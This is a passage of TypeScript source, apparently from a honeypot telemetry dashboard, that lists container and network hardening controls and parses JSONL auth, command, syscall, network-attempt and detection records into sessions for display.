    enforcedValue: "read_only: true · no-new-privileges · cap_drop ALL · pids_limit 100",
    scope: "docker-compose.yml / docker-compose.research.yml",
    status: "enforced",
    detail: "Drops ALL Linux capabilities (adds back only sshd/strace minimums; drops NET_RAW and MKNOD) with bounded noexec tmpfs mounts for /tmp, /var/tmp, and /run and IPv6 disabled.",
  },
  {
    id: "log-isolation",
    layer: "honeypot",
    control: "Write-only raw telemetry & hash-chained integrity manifests",
    enforcedValue: "events/syscalls 0662 · rotated & auth 0640 · integrity_manifest.jsonl",
    scope: "honeypot_logs volume & src/integrity.rs",
    status: "enforced",
    detail: "Denies deploy directory listing or reading of /var/log/sysstat; comm-agent verifies retention budgets and seals output batches with SHA-256 chain hashes and optional HMAC.",
  },
  {
    id: "agent-network",
    layer: "comm-agent",
    control: "Offline cleaner, deterministic rules & ML isolation",
    enforcedValue: "network_mode: none · UID 10001 · cap_drop ALL",
    scope: "comm-agent container (cleaner + detect + intent)",
    status: "enforced",
    detail: "Correlates auth, command lifecycle, TraceEnvelopes, DNS/egress attempts, pinned ATT&CK v15.1 rules, and local Candle embeddings completely offline with zero Docker socket access.",
  },
  {
    id: "loopback-bind",
    layer: "host-profile",
    control: "Loopback default vs egress-firewalled research VM",
    enforcedValue: "127.0.0.1:2222 (local) · DOCKER-USER + 192.0.2.53 DNS sinkhole",
    scope: "deploy/egress-firewall.sh & analyst API Bearer auth",
    status: "operator-managed",
    detail: "Default docker-compose.yml exposes SSH only on 127.0.0.1:2222; research VMs enforce stateful default-deny egress via egress-firewall.sh. Analyst HTTP API enforces loopback bind and constant-time Bearer auth.",
  },
];

export function buildSessions(
  events: CommandTelemetry[],
  activeIds?: Set<string>,
  detections: DetectionRecord[] = [],
  networkAttempts: NetworkAttemptRecord[] = []
): SessionRecord[] {
  const bySession = new Map<string, CommandTelemetry[]>();
  for (const event of events) {
    const arr = bySession.get(event.session_id) ?? [];
    arr.push(event);
    bySession.set(event.session_id, arr);
  }

  const detCountBySession = new Map<string, number>();
  for (const d of detections) {
    if (d.session_id) {
      detCountBySession.set(d.session_id, (detCountBySession.get(d.session_id) ?? 0) + 1);
    }
  }
  const netCountBySession = new Map<string, number>();
  for (const n of networkAttempts) {
    if (n.session_id) {
      netCountBySession.set(n.session_id, (netCountBySession.get(n.session_id) ?? 0) + 1);
    }
  }

  const sessions: SessionRecord[] = [];
  for (const [session_id, items] of bySession.entries()) {
    const sorted = [...items].sort((a, b) => a.command_ts.localeCompare(b.command_ts));
    const first = sorted[0]!;
    const last = sorted[sorted.length - 1]!;
    const progression =
      last.session_progression.length > 0
        ? last.session_progression
        : sorted.map(item => item.predicted_tactic_id);

    const peak = [...sorted].sort((a, b) => compareSeverity(a.severity, b.severity))[0]!;
    const tacticCounts = new Map<string, { count: number; name: string }>();
    let decodedCount = 0;
    for (const item of sorted) {
      if (item.raw && item.raw !== item.cmd) decodedCount += 1;
      const cur = tacticCounts.get(item.predicted_tactic_id) ?? { count: 0, name: item.predicted_tactic_name };
      cur.count += 1;
      tacticCounts.set(item.predicted_tactic_id, cur);
    }
    const topTactic = [...tacticCounts.entries()].sort((a, b) => b[1].count - a[1].count)[0];
    const isActive = activeIds ? activeIds.has(session_id) : session_id === "1a22ae6fdd5-4d68" || session_id === "1a22ae5c910-4b11";

    sessions.push({
      session_id,
      src_ip: first.src_ip,
      src_port: first.src_port,
      user: first.user,
      mode: first.mode,
      started_at: first.command_ts,
      ended_at: isActive ? undefined : (last.end_ts ?? last.command_ts),
      active: isActive,
      commands: sorted,
      progression,
      peak_severity: peak.severity,
      decoded_count: decodedCount,
      top_tactic_id: topTactic ? topTactic[0] : last.predicted_tactic_id,
      top_tactic_name: topTactic ? topTactic[1].name : last.predicted_tactic_name,
      detection_count: detCountBySession.get(session_id) ?? 0,
      network_attempt_count: netCountBySession.get(session_id) ?? 0,
    });
  }

  return sessions.sort((a, b) => b.started_at.localeCompare(a.started_at));
}

export function createSampleDataset(): TelemetryDataset {
  const events: CommandTelemetry[] = SAMPLE_EVENTS_SEED.map((item, idx) => {
    const severity = inferSeverity(item.predicted_tactic_id, item.confidence, item.cmd, Boolean(item.raw));
    const summaryRecord = {
      timestamp: item.analyzed_at,
      command_ts: item.command_ts,
      command_id: item.command_id,
      src_ip: item.src_ip,
      session_id: item.session_id,
      input_command: item.cmd,
      exit_code: item.exit_code,
      trace_status: item.trace_status,
      previous_tactic: item.previous_tactic,
      predicted_tactic_id: item.predicted_tactic_id,
      predicted_tactic_name: item.predicted_tactic_name,
      confidence: item.confidence,
      likely_next_tactics: item.likely_next_tactics,
      possible_techniques: item.possible_techniques,
      session_progression: item.session_progression,
    };
    return {
      ...item,
      id: item.command_id ?? `${item.session_id}-${idx}`,
      severity,
      raw_jsonl: JSON.stringify(summaryRecord, null, 2),
    };
  }).sort((a, b) => b.command_ts.localeCompare(a.command_ts));

  return {
    source: "sample",
    sourceLabel: "Built-in telemetry snapshot",
    loadedAt: new Date().toISOString(),
    hostLabel: "web-prod-01",
    events,
    sessions: buildSessions(events, undefined, SAMPLE_DETECTIONS, SAMPLE_NETWORK_ATTEMPTS),
    authEvents: SAMPLE_AUTH_EVENTS,
    networkAttempts: SAMPLE_NETWORK_ATTEMPTS,
    detections: SAMPLE_DETECTIONS,
    storageStatus: {
      limit_policy: "rotate_and_prune",
      any_limit_reached: false,
      any_writes_halted: false,
      agent_output: { total_bytes: 38420, budget_bytes: 268435456, usage_pct: 0.01 },
      raw_honeypot: { total_bytes: 24110, budget_bytes: 134217728, usage_pct: 0.02 },
    },
    rawSyscallsCount: events.reduce((acc, ev) => acc + ev.syscalls.length, 0),
    notes: [
      "Populated from BlackSpider's schema v1 streams: auth_events.jsonl, clean_events.jsonl, command_telemetry.jsonl, clean_syscalls.jsonl, network_attempts.jsonl, detections.jsonl, and intent_output_log.jsonl.",
    ],
  };
}

export interface RawTelemetryBundle {
  intentSummaryText?: string;
  intentFullText?: string;
  cleanEventsText?: string;
  commandTelemetryText?: string;
  cleanSyscallsJsonlText?: string;
  authEventsText?: string;
  networkAttemptsText?: string;
  detectionsText?: string;
  storageStatusText?: string;
  eventsText?: string;
  syscallsText?: string;
  source?: "local-api" | "analyst-api" | "uploaded";
  sourceLabel?: string;
}

function safeJsonLines(text: string | undefined): Array<Record<string, unknown>> {
  if (!text) return [];
  const rows: Array<Record<string, unknown>> = [];
  for (const line of text.split(/\r?\n/)) {
    const trimmed = line.trim();
    if (!trimmed) continue;
    try {
      const parsed = JSON.parse(trimmed);
      if (parsed && typeof parsed === "object" && !Array.isArray(parsed)) {
        rows.push(parsed as Record<string, unknown>);
      }
    } catch {
      // Ignore partial or malformed lines (matches BlackSpider Tailer behavior).
    }
  }
  return rows;
}

function asString(v: unknown, fallback = ""): string {
  return typeof v === "string" ? v : fallback;
}

function asNumber(v: unknown, fallback = 0): number {
  return typeof v === "number" && Number.isFinite(v) ? v : fallback;
}

function asOptionalNumber(v: unknown): number | undefined {
  return typeof v === "number" && Number.isFinite(v) ? v : undefined;
}

function asTraceStatus(v: unknown): TraceStatus | undefined {
  if (
    v === "captured" ||
    v === "truncated" ||
    v === "empty" ||
    v === "untraced_builtin" ||
    v === "simulated_persona" ||
    v === "strace_unavailable" ||
    v === "failed"
  ) {
    return v;
  }
  return undefined;
}

function asSeverity(v: unknown): RiskSeverity | undefined {
  if (v === "critical" || v === "high" || v === "medium" || v === "low") return v;
  return undefined;
}

function detectEncoding(raw: string | undefined): "base64" | "hex" | undefined {
  if (!raw) return undefined;
  return /^[0-9a-fA-F\s]+$/.test(raw) ? "hex" : "base64";
}

function parseStorageStatus(text: string | undefined): StorageStatusSummary | undefined {
  if (!text) return undefined;
  try {
    const parsed = JSON.parse(text) as Record<string, unknown>;
    if (!parsed || typeof parsed !== "object") return undefined;
    const agent = parsed.agent_output as Record<string, unknown> | undefined;
    const raw = parsed.raw_honeypot as Record<string, unknown> | undefined;
    return {
      limit_policy: asString(parsed.limit_policy, "rotate_and_prune"),
      any_limit_reached: Boolean(parsed.any_limit_reached),
      any_writes_halted: Boolean(parsed.any_writes_halted),
      ...(agent && typeof agent === "object"
        ? {
            agent_output: {
              total_bytes: asNumber(agent.total_bytes),
              budget_bytes: asNumber(agent.budget_bytes),
              usage_pct: asNumber(agent.usage_pct),
            },
          }
        : {}),
      ...(raw && typeof raw === "object"
        ? {
            raw_honeypot: {
              total_bytes: asNumber(raw.total_bytes),
              budget_bytes: asNumber(raw.budget_bytes),
              usage_pct: asNumber(raw.usage_pct),
            },
          }
        : {}),
    };
  } catch {
    return undefined;
  }
}

export function parseTelemetryBundle(bundle: RawTelemetryBundle): TelemetryDataset {
  const intentRows = safeJsonLines(bundle.intentSummaryText);
  const fullRows = safeJsonLines(bundle.intentFullText);
  const cleanRows = safeJsonLines(bundle.cleanEventsText);
  const lifecycleRows = safeJsonLines(bundle.commandTelemetryText);
  const traceEnvelopeRows = safeJsonLines(bundle.cleanSyscallsJsonlText);
  const authRows = safeJsonLines(bundle.authEventsText);
  const networkRows = safeJsonLines(bundle.networkAttemptsText);
  const detectionRows = safeJsonLines(bundle.detectionsText);
  const rawEventRows = safeJsonLines(bundle.eventsText);
  const storageStatus = parseStorageStatus(bundle.storageStatusText);

  const sessionMeta = new Map<string, { user: string; mode: SessionMode; src_ip?: string; src_port?: number; active: boolean }>();
  const cwdByKey = new Map<string, string>();
  const closedSessionIds = new Set<string>();

  for (const ev of rawEventRows) {
    const session = asString(ev.session);
    if (!session) continue;
    const kind = asString(ev.event);
    const meta = sessionMeta.get(session) ?? {
      user: "deploy",
      mode: "interactive" as SessionMode,
      src_ip: typeof ev.src_ip === "string" ? ev.src_ip : undefined,
      src_port: asOptionalNumber(ev.src_port),
      active: true,
    };
    if (kind === "session_start") {
      meta.user = asString(ev.user, "deploy");
      meta.mode = ev.mode === "exec" ? "exec" : "interactive";
      if (typeof ev.src_ip === "string") meta.src_ip = ev.src_ip;
      if (typeof ev.src_port === "number") meta.src_port = ev.src_port;
      meta.active = true;
    } else if (kind === "session_end") {
      meta.active = false;
      closedSessionIds.add(session);
    } else if (kind === "command") {
      const ts = asString(ev.ts);
      const cwd = asString(ev.cwd, "/home/deploy");
      cwdByKey.set(`${session}|${ts}`, cwd);
      const cid = asString(ev.command_id);
      if (cid) cwdByKey.set(cid, cwd);
    }
    sessionMeta.set(session, meta);
  }

  const authEvents: AuthEventRecord[] = [];
  for (const row of authRows) {
    const authResult = asString(row.auth_result);
    if (
      authResult !== "failed" &&
      authResult !== "success" &&
      authResult !== "disconnected" &&
      authResult !== "session_end"
    ) {
      continue;
    }
    const sid = asString(row.session_id) || undefined;
    if (sid) {
      const existing = sessionMeta.get(sid) ?? {
        user: asString(row.username, "deploy"),
        mode: "interactive" as SessionMode,
        src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
        src_port: asOptionalNumber(row.src_port),
        active: authResult !== "session_end" && authResult !== "disconnected",
      };
      if (typeof row.username === "string" && row.username) existing.user = row.username;
      if (typeof row.src_ip === "string" && row.src_ip) existing.src_ip = row.src_ip;
      if (typeof row.src_port === "number") existing.src_port = row.src_port;
      if (authResult === "session_end" || authResult === "disconnected") {
        existing.active = false;
        closedSessionIds.add(sid);
      }
      sessionMeta.set(sid, existing);
    }
    authEvents.push({
      schema_version: asNumber(row.schema_version, 1),
      ts: asString(row.ts),
      event_id: asString(row.event_id),
      src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
      src_port: asOptionalNumber(row.src_port),
      username: typeof row.username === "string" ? row.username : undefined,
      auth_result: authResult,
      auth_method: typeof row.auth_method === "string" ? row.auth_method : undefined,
      session_id: sid,
      auth_event_id: typeof row.auth_event_id === "string" ? row.auth_event_id : undefined,
      sshd_pid: asOptionalNumber(row.sshd_pid),
      invalid_user: typeof row.invalid_user === "boolean" ? row.invalid_user : undefined,
      preauth: typeof row.preauth === "boolean" ? row.preauth : undefined,
      reason: typeof row.reason === "string" ? row.reason : undefined,
      commands: asOptionalNumber(row.commands),
      duration_ms: asOptionalNumber(row.duration_ms),
    });
  }

  const networkAttempts: NetworkAttemptRecord[] = [];
  for (const row of networkRows) {
    const outcome = asString(row.outcome, "unconfirmed");
    networkAttempts.push({
      schema_version: asNumber(row.schema_version, 1),
      ts: asString(row.ts),
      source: row.source === "host_firewall" ? "host_firewall" : "syscall_trace",
      session_id: typeof row.session_id === "string" ? row.session_id : undefined,
      command_id: typeof row.command_id === "string" ? row.command_id : undefined,
      pid: asOptionalNumber(row.pid),
      process: typeof row.process === "string" ? row.process : undefined,
      exe: typeof row.exe === "string" ? row.exe : undefined,
      syscall: asString(row.syscall),
      family: asString(row.family),
      protocol: asString(row.protocol),
      dst_host: typeof row.dst_host === "string" ? row.dst_host : undefined,
      dst_ip: asString(row.dst_ip),
      dst_port: asOptionalNumber(row.dst_port),
      dns_query: typeof row.dns_query === "string" ? row.dns_query : undefined,
      dns_qtype: typeof row.dns_qtype === "string" ? row.dns_qtype : undefined,
      outcome:
        outcome === "denied" || outcome === "timed_out" || outcome === "policy_allowed"
          ? outcome
          : "unconfirmed",
      result: asString(row.result),
      raw: typeof row.raw === "string" ? row.raw : undefined,
    });
  }

  const detections: DetectionRecord[] = [];
  for (const row of detectionRows) {
    const severity = asSeverity(row.severity) ?? "medium";
    const tier = asString(row.confidence_tier, "moderate");
    const evidenceRaw = Array.isArray(row.evidence_summary)
      ? row.evidence_summary
      : Array.isArray(row.resolved_evidence)
        ? row.resolved_evidence
        : [];
    detections.push({
      schema_version: asNumber(row.schema_version, 1),
      ts: asString(row.ts),
      detection_id: asString(row.detection_id),
      rule_id: asString(row.rule_id),
      rule_version: asString(row.rule_version, "1.0.0"),
      mitre_data_version: asString(row.mitre_data_version, "ATT&CK-Enterprise-Linux-v15.1"),
      title: asString(row.title),
      severity,
      confidence: asNumber(row.confidence, 0.5),
      confidence_tier: tier === "high" || tier === "tentative" ? tier : "moderate",
      confidence_rationale: asString(row.confidence_rationale),
      supporting_event_ids: Array.isArray(row.supporting_event_ids)
        ? row.supporting_event_ids.filter((x): x is string => typeof x === "string")
        : [],
      evidence: evidenceRaw
        .filter((x): x is Record<string, unknown> => Boolean(x && typeof x === "object"))
        .map(ev => ({
          source: typeof ev.source === "string" ? ev.source : undefined,
          kind: typeof ev.kind === "string" ? ev.kind : undefined,
          event_id: asString(ev.event_id),
          session_id: typeof ev.session_id === "string" ? ev.session_id : undefined,
          command_id: typeof ev.command_id === "string" ? ev.command_id : undefined,
          ts: typeof ev.ts === "string" ? ev.ts : undefined,
          detail: asString(ev.detail),
        })),
      tactic_ids: Array.isArray(row.tactic_ids)
        ? row.tactic_ids.filter((x): x is string => typeof x === "string")
        : [],
      technique_ids: Array.isArray(row.technique_ids)
        ? row.technique_ids.filter((x): x is string => typeof x === "string")
        : [],
      attribution_specificity: row.attribution_specificity === "tactic_only" ? "tactic_only" : "exact_technique",
      session_id: typeof row.session_id === "string" ? row.session_id : undefined,
      campaign_key: asString(row.campaign_key),
      src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
    });
  }

  // Index TraceEnvelopes from clean_syscalls.jsonl by command_id.
  const syscallsByCommandId = new Map<string, SyscallLine[]>();
  let envelopeLineCount = 0;
  for (const env of traceEnvelopeRows) {
    const cid = asString(env.command_id);
    const lines = Array.isArray(env.lines) ? env.lines.filter((l): l is string => typeof l === "string") : [];
    const existing = syscallsByCommandId.get(cid) ?? [];
    for (const rawLine of lines) {
      envelopeLineCount += 1;
      const parsed = parseStraceLine(rawLine, existing.length + 1);
      if (parsed) existing.push(parsed);
    }
    if (cid) syscallsByCommandId.set(cid, existing);
  }

  const cleanByCmdId = new Map<string, Record<string, unknown>>();
  const cleanByKey = new Map<string, { command_id?: string; raw?: string; src_ip?: string; cwd?: string }>();
  for (const row of cleanRows) {
    const cid = asString(row.command_id);
    if (cid) cleanByCmdId.set(cid, row);
    const session = asString(row.session);
    const ts = asString(row.ts);
    const cmd = asString(row.cmd);
    if (session && cmd) {
      cleanByKey.set(`${session}|${ts}|${cmd}`, {
        command_id: cid || undefined,
        raw: typeof row.raw === "string" ? row.raw : undefined,
        src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
        cwd: typeof row.cwd === "string" ? row.cwd : undefined,
      });
    }
  }

  const lifecycleByCmdId = new Map<string, Record<string, unknown>>();
  const lifecycleByKey = new Map<string, Record<string, unknown>>();
  for (const lc of lifecycleRows) {
    const cid = asString(lc.command_id);
    if (cid) lifecycleByCmdId.set(cid, lc);
    const sid = asString(lc.session_id);
    const ts = asString(lc.start_ts);
    const cmd = asString(lc.normalized_command) || asString(lc.typed_command);
    if (sid && cmd) {
      lifecycleByKey.set(`${sid}|${ts}|${cmd}`, lc);
    }
  }

  const intentByCmdId = new Map<string, Record<string, unknown>>();
  for (const row of intentRows) {
    const cid = asString(row.command_id);
    if (cid) intentByCmdId.set(cid, row);
  }

  const fullByKey = new Map<string, Record<string, number>>();
  for (const row of fullRows) {
    const session = asString(row.session_id);
    const ts = asString(row.command_ts);
    const cmd = asString(row.input_command);
    if (!session || !cmd) continue;
    const rawProbs = row.all_tactic_probabilities;
    if (rawProbs && typeof rawProbs === "object" && !Array.isArray(rawProbs)) {
      const probs: Record<string, number> = {};
      for (const [k, v] of Object.entries(rawProbs)) {
        if (typeof v === "number" && Number.isFinite(v)) probs[k] = v;
      }
      fullByKey.set(`${session}|${ts}|${cmd}`, probs);
    }
  }

  const legacySyscalls = (bundle.syscallsText ?? "")
    .split(/\r?\n/)
    .map((line, i) => parseStraceLine(line, i + 1))
    .filter((s): s is SyscallLine => s !== null);

  const events: CommandTelemetry[] = [];
  const coveredCmdIds = new Set<string>();

  if (intentRows.length > 0) {
    intentRows.forEach((row, idx) => {
      const session_id = asString(row.session_id, "unknown");
      const command_ts = asString(row.command_ts) || asString(row.timestamp);
      const cmd = asString(row.input_command);
      if (!cmd) return;

      const rowCid = asString(row.command_id) || undefined;
      const meta = sessionMeta.get(session_id);
      const clean = (rowCid ? cleanByCmdId.get(rowCid) : undefined) ?? cleanByKey.get(`${session_id}|${command_ts}|${cmd}`);
      const cleanCid = rowCid ?? (clean && "command_id" in clean && typeof clean.command_id === "string" ? clean.command_id : undefined);
      const lc =
        (cleanCid ? lifecycleByCmdId.get(cleanCid) : undefined) ??
        lifecycleByKey.get(`${session_id}|${command_ts}|${cmd}`);
      const command_id = cleanCid ?? (lc ? asString(lc.command_id) || undefined : undefined);
      if (command_id) coveredCmdIds.add(command_id);

      const tacticId = asString(row.predicted_tactic_id, "TA0007");
      const predictedName = tacticName(tacticId, typeof row.predicted_tactic_name === "string" ? row.predicted_tactic_name : null);
      const confidence = asNumber(row.confidence, 0);
      const probs = fullByKey.get(`${session_id}|${command_ts}|${cmd}`) ?? { [tacticId]: confidence };

      const nextTactics: NextTactic[] = Array.isArray(row.likely_next_tactics)
        ? row.likely_next_tactics
            .filter((item): item is Record<string, unknown> => Boolean(item && typeof item === "object"))
            .map(item => ({
              tactic_id: asString(item.tactic_id, "TA0007"),
              probability: asNumber(item.probability, 0),
            }))
        : [];

      const techniques: TechniqueSummary[] = Array.isArray(row.possible_techniques)
        ? row.possible_techniques
            .filter((item): item is Record<string, unknown> => Boolean(item && typeof item === "object"))
            .map(item => ({
              technique_id: asString(item.technique_id, "T0000"),
              name: asString(item.name, "Unknown technique"),
              description: asString(item.description, ""),
            }))
        : [];

      const progression = Array.isArray(row.session_progression)
        ? row.session_progression.filter((t): t is string => typeof t === "string")
        : [tacticId];

      const typedFromLc = lc && typeof lc.typed_command === "string" && lc.typed_command !== cmd ? lc.typed_command : undefined;
      const rawFromClean = clean && typeof clean.raw === "string" ? clean.raw : undefined;
      const raw = rawFromClean ?? typedFromLc;
      const encoding = detectEncoding(raw);

      events.push({
        id: command_id ?? `${session_id}-${idx}`,
        command_id,
        session_id,
        command_ts,
        end_ts: lc ? asString(lc.end_ts) || undefined : undefined,
        duration_ms: lc ? asOptionalNumber(lc.duration_ms) : undefined,
        analyzed_at: asString(row.timestamp, command_ts),
        src_ip: asString(row.src_ip, (clean && typeof clean.src_ip === "string" ? clean.src_ip : undefined) ?? (lc ? asString(lc.src_ip) || undefined : undefined) ?? meta?.src_ip ?? "local"),
        src_port: (lc ? asOptionalNumber(lc.src_port) : undefined) ?? meta?.src_port,
        user: meta?.user ?? "deploy",
        mode: meta?.mode ?? "interactive",
        cwd:
          (lc && typeof lc.cwd === "string" ? lc.cwd : undefined) ??
          (clean && typeof clean.cwd === "string" ? clean.cwd : undefined) ??
          (command_id ? cwdByKey.get(command_id) : undefined) ??
          cwdByKey.get(`${session_id}|${command_ts}`) ??
          "/home/deploy",
        cmd,
        raw,
        encoding,
        exit_code: lc && "exit_code" in lc ? (typeof lc.exit_code === "number" ? lc.exit_code : null) : undefined,
        trace_status: lc ? asTraceStatus(lc.trace_status) : undefined,
        trace_bytes: lc ? asOptionalNumber(lc.trace_bytes) : undefined,
        trace_truncated: lc && typeof lc.trace_truncated === "boolean" ? lc.trace_truncated : undefined,
        trace_ref: lc && typeof lc.trace_ref === "string" ? lc.trace_ref : undefined,
        previous_tactic: typeof row.previous_tactic === "string" ? row.previous_tactic : null,
        predicted_tactic_id: tacticId,
        predicted_tactic_name: predictedName,
        confidence,
        severity: inferSeverity(tacticId, confidence, cmd, Boolean(raw)),
        likely_next_tactics: nextTactics,
        possible_techniques: techniques,
        session_progression: progression,
        all_tactic_probabilities: probs,
        syscalls: command_id ? (syscallsByCommandId.get(command_id) ?? []) : [],
        raw_jsonl: JSON.stringify(lc ? { intent: row, telemetry: lc } : row, null, 2),
      });
    });
  }

  // Add any command_telemetry.jsonl / clean_events.jsonl commands not already represented by intent_output_log.jsonl.
  if (lifecycleRows.length > 0) {
    lifecycleRows.forEach((lc, idx) => {
      const cid = asString(lc.command_id);
      if (cid && coveredCmdIds.has(cid)) return;
      const session_id = asString(lc.session_id, "unknown");
      const command_ts = asString(lc.start_ts);
      const cmd = asString(lc.normalized_command) || asString(lc.typed_command);
      if (!cmd) return;
      if (cid) coveredCmdIds.add(cid);

      const clean = cid ? cleanByCmdId.get(cid) : undefined;
      const typed = typeof lc.typed_command === "string" && lc.typed_command !== cmd ? lc.typed_command : undefined;
      const raw = (clean && typeof clean.raw === "string" ? clean.raw : undefined) ?? typed;
      const meta = sessionMeta.get(session_id);
      const hint = cid ? intentByCmdId.get(cid) : undefined;
      const tacticId = hint ? asString(hint.predicted_tactic_id, "TA0007") : "TA0007";
      const tacticLabel = hint
        ? tacticName(tacticId, typeof hint.predicted_tactic_name === "string" ? hint.predicted_tactic_name : null)
        : "Unclassified (cleaner-only)";
      const confidence = hint ? asNumber(hint.confidence, 0) : 0;

      events.push({
        id: cid || `${session_id}-lc-${idx}`,
        command_id: cid || undefined,
        session_id,
        command_ts,
        end_ts: asString(lc.end_ts) || undefined,
        duration_ms: asOptionalNumber(lc.duration_ms),
        analyzed_at: asString(lc.end_ts, command_ts),
        src_ip: asString(lc.src_ip, meta?.src_ip ?? "local"),
        src_port: asOptionalNumber(lc.src_port) ?? meta?.src_port,
        user: meta?.user ?? "deploy",
        mode: meta?.mode ?? "interactive",
        cwd: asString(lc.cwd, "/home/deploy"),
        cmd,
        raw,
        encoding: detectEncoding(raw),
        exit_code: typeof lc.exit_code === "number" ? lc.exit_code : null,
        trace_status: asTraceStatus(lc.trace_status),
        trace_bytes: asOptionalNumber(lc.trace_bytes),
        trace_truncated: typeof lc.trace_truncated === "boolean" ? lc.trace_truncated : undefined,
        trace_ref: typeof lc.trace_ref === "string" ? lc.trace_ref : undefined,
        previous_tactic: null,
        predicted_tactic_id: tacticId,
        predicted_tactic_name: tacticLabel,
        confidence,
        severity: inferSeverity(tacticId, Math.max(confidence, 0.5), cmd, Boolean(raw)),
        likely_next_tactics: [],
        possible_techniques: [],
        session_progression: hint ? [tacticId] : [],
        all_tactic_probabilities: hint ? { [tacticId]: confidence } : {},
        syscalls: cid ? (syscallsByCommandId.get(cid) ?? []) : [],
        raw_jsonl: JSON.stringify(lc, null, 2),
      });
    });
  } else if (intentRows.length === 0 && cleanRows.length > 0) {
    cleanRows.forEach((row, idx) => {
      const session_id = asString(row.session, "unknown");
      const command_ts = asString(row.ts);
      const cmd = asString(row.cmd);
      if (!cmd) return;
      const cid = asString(row.command_id) || undefined;
      const raw = typeof row.raw === "string" ? row.raw : undefined;
      const meta = sessionMeta.get(session_id);
      events.push({
        id: cid ?? `${session_id}-${idx}`,
        command_id: cid,
        session_id,
        command_ts,
        analyzed_at: command_ts,
        src_ip: asString(row.src_ip, meta?.src_ip ?? "local"),
        src_port: meta?.src_port,
        user: meta?.user ?? "deploy",
        mode: meta?.mode ?? "interactive",
        cwd: asString(row.cwd, cwdByKey.get(`${session_id}|${command_ts}`) ?? "/home/deploy"),
        cmd,
        raw,
        encoding: detectEncoding(raw),
        previous_tactic: null,
        predicted_tactic_id: "TA0007",
        predicted_tactic_name: "Unclassified (cleaner-only)",
        confidence: 0,
        severity: inferSeverity("TA0007", 0.5, cmd, Boolean(raw)),
        likely_next_tactics: [],
        possible_techniques: [],
        session_progression: [],
        all_tactic_probabilities: {},
        syscalls: cid ? (syscallsByCommandId.get(cid) ?? []) : [],
        raw_jsonl: JSON.stringify(row, null, 2),
      });
    });
  }

  // Legacy clean_syscalls.log fallback if no structured clean_syscalls.jsonl envelopes were provided.
  if (events.length > 0 && traceEnvelopeRows.length === 0 && legacySyscalls.length > 0) {
    for (const ev of events) {
      const bin = ev.cmd.trim().split(/\s+/)[0]?.replace(/^.*\//, "") ?? "";
      if (!bin) continue;
      const matched = legacySyscalls.filter(s => s.args.includes(bin)).slice(0, 12);
      if (matched.length > 0) ev.syscalls = matched;
    }
    if (events.every(ev => ev.syscalls.length === 0)) {
      events[0]!.syscalls = legacySyscalls.slice(0, 20);
    }
  }

  events.sort((a, b) => b.command_ts.localeCompare(a.command_ts));

  const activeIds = new Set<string>();
  for (const [id, meta] of sessionMeta.entries()) {
    if (meta.active && !closedSessionIds.has(id)) activeIds.add(id);
  }

  const notes: string[] = [];
  if (intentRows.length === 0 && (lifecycleRows.length > 0 || cleanRows.length > 0)) {
    notes.push("Loaded cleaner telemetry without intent_output_log.jsonl — ML tactic hints omitted; behavioral rules & syscalls active.");
  }
  if (traceEnvelopeRows.length > 0) {
    notes.push(`Correlated ${traceEnvelopeRows.length} TraceEnvelope chunk(s) (${envelopeLineCount} syscall lines) from clean_syscalls.jsonl.`);
  } else if (legacySyscalls.length > 0) {
    notes.push(`Parsed ${legacySyscalls.length} legacy strace syscall entries from clean_syscalls.log.`);
  }
  if (detections.length > 0) {
    notes.push(`Loaded ${detections.length} deterministic behavioral detection(s) from detections.jsonl.`);
  }

  return {
    source: bundle.source ?? "uploaded",
    sourceLabel: bundle.sourceLabel ?? "Loaded JSONL telemetry",
    loadedAt: new Date().toISOString(),
    hostLabel: "web-prod-01",
    events,
    sessions: buildSessions(events, sessionMeta.size > 0 ? activeIds : new Set(), detections, networkAttempts),
    authEvents,
    networkAttempts,
    detections,
    storageStatus,
    rawSyscallsCount: envelopeLineCount > 0 ? envelopeLineCount : legacySyscalls.length,
    notes,
  };
}

/**
 * Converts a `blackspider analyst` `/api/v1/snapshot` or `/api/v1/export.json` payload
 * into the frontend `TelemetryDataset` shape.
 */
export function parseAnalystApiSnapshot(
  rawPayload: unknown,
  opts?: {
    source?: "analyst-api" | "uploaded";
    sourceLabel?: string;
    tracesByCommandId?: Record<string, Array<{ line_number?: number; text?: string }>>;
  }
): TelemetryDataset {
  const root = rawPayload && typeof rawPayload === "object" ? (rawPayload as Record<string, unknown>) : {};
  const snap =
    root.snapshot && typeof root.snapshot === "object"
      ? (root.snapshot as Record<string, unknown>)
      : root;

  const rawCommands = Array.isArray(snap.commands) ? snap.commands : [];
  const rawSessions = Array.isArray(snap.sessions) ? snap.sessions : [];
  const rawAuthCampaigns = Array.isArray(snap.auth_campaigns) ? snap.auth_campaigns : [];
  const rawNetworks = Array.isArray(snap.network_attempts) ? snap.network_attempts : [];
  const rawDetections = Array.isArray(snap.detections) ? snap.detections : [];

  const sessionInfo = new Map<string, { user: string; endedAt?: string; srcPort?: number }>();
  for (const s of rawSessions) {
    if (!s || typeof s !== "object") continue;
    const rec = s as Record<string, unknown>;
    const sid = asString(rec.session_id);
    if (!sid) continue;
    sessionInfo.set(sid, {
      user: asString(rec.user, "deploy"),
      endedAt: typeof rec.ended_at === "string" ? rec.ended_at : undefined,
      srcPort: asOptionalNumber(rec.src_port),
    });
  }

  const authEvents: AuthEventRecord[] = [];
  for (const camp of rawAuthCampaigns) {
    if (!camp || typeof camp !== "object") continue;
    const evs = (camp as Record<string, unknown>).events;
    if (!Array.isArray(evs)) continue;
    for (const ev of evs) {
      if (!ev || typeof ev !== "object") continue;
      const row = ev as Record<string, unknown>;
      const authResult = asString(row.auth_result);
      if (
        authResult === "failed" ||
        authResult === "success" ||
        authResult === "disconnected" ||
        authResult === "session_end"
      ) {
        authEvents.push({
          schema_version: asNumber(row.schema_version, 1),
          ts: asString(row.ts),
          event_id: asString(row.event_id),
          src_ip: typeof row.src_ip === "string" ? row.src_ip : undefined,
          src_port: asOptionalNumber(row.src_port),
          username: typeof row.username === "string" ? row.username : undefined,
          auth_result: authResult,
          auth_method: typeof row.auth_method === "string" ? row.auth_method : undefined,
          session_id: typeof row.session_id === "string" ? row.session_id : undefined,
          auth_event_id: typeof row.auth_event_id === "string" ? row.auth_event_id : undefined,
          sshd_pid: asOptionalNumber(row.sshd_pid),
          invalid_user: typeof row.invalid_user === "boolean" ? row.invalid_user : undefined,
          preauth: typeof row.preauth === "boolean" ? row.preauth : undefined,
          reason: typeof row.reason === "string" ? row.reason : undefined,
